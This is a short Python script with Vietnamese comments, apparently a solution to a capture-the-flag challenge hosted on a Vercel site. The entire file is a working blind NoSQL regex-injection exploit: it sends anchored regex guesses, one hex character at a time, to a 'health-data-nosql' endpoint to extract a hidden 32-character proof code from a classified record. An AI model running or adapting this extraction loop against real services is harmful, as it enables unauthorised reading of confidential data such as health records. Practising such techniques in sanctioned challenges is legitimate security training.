import requests
import string

# LẤY THÔNG TIN NÀY TỪ URL WEB CỦA BẠN
BASE_URL = "https://hackforachangemarch2026.vercel.app/api/health-data-nosql"
SEED = "d997f21b5e67610689b0552e76c2cbb9953da5af39127eb3860e7d52553e160b"

chars = "0123456789abcdef" # Các ký tự hex
proof = ""

print("Đang bắt đầu dò tìm Proof code...")

for i in range(32): # Thường proof code dài 32 ký tự
    for c in chars:
        test_regex = f"^{proof}{c}"
        payload = {
            "record_id": "TRL-CLASSIFIED",
            "regex": test_regex
        }
        params = {
            "seed": SEED,
            "action": "extract"
        }
        
        response = requests.post(BASE_URL, params=params, json=payload)
        data = response.json()
        
        if data.get("match"):
            proof += c
            print(f"Tìm thấy ký tự {i+1}: {proof}")
            break

print(f"Hoàn thành! Proof code của bạn là: {proof}")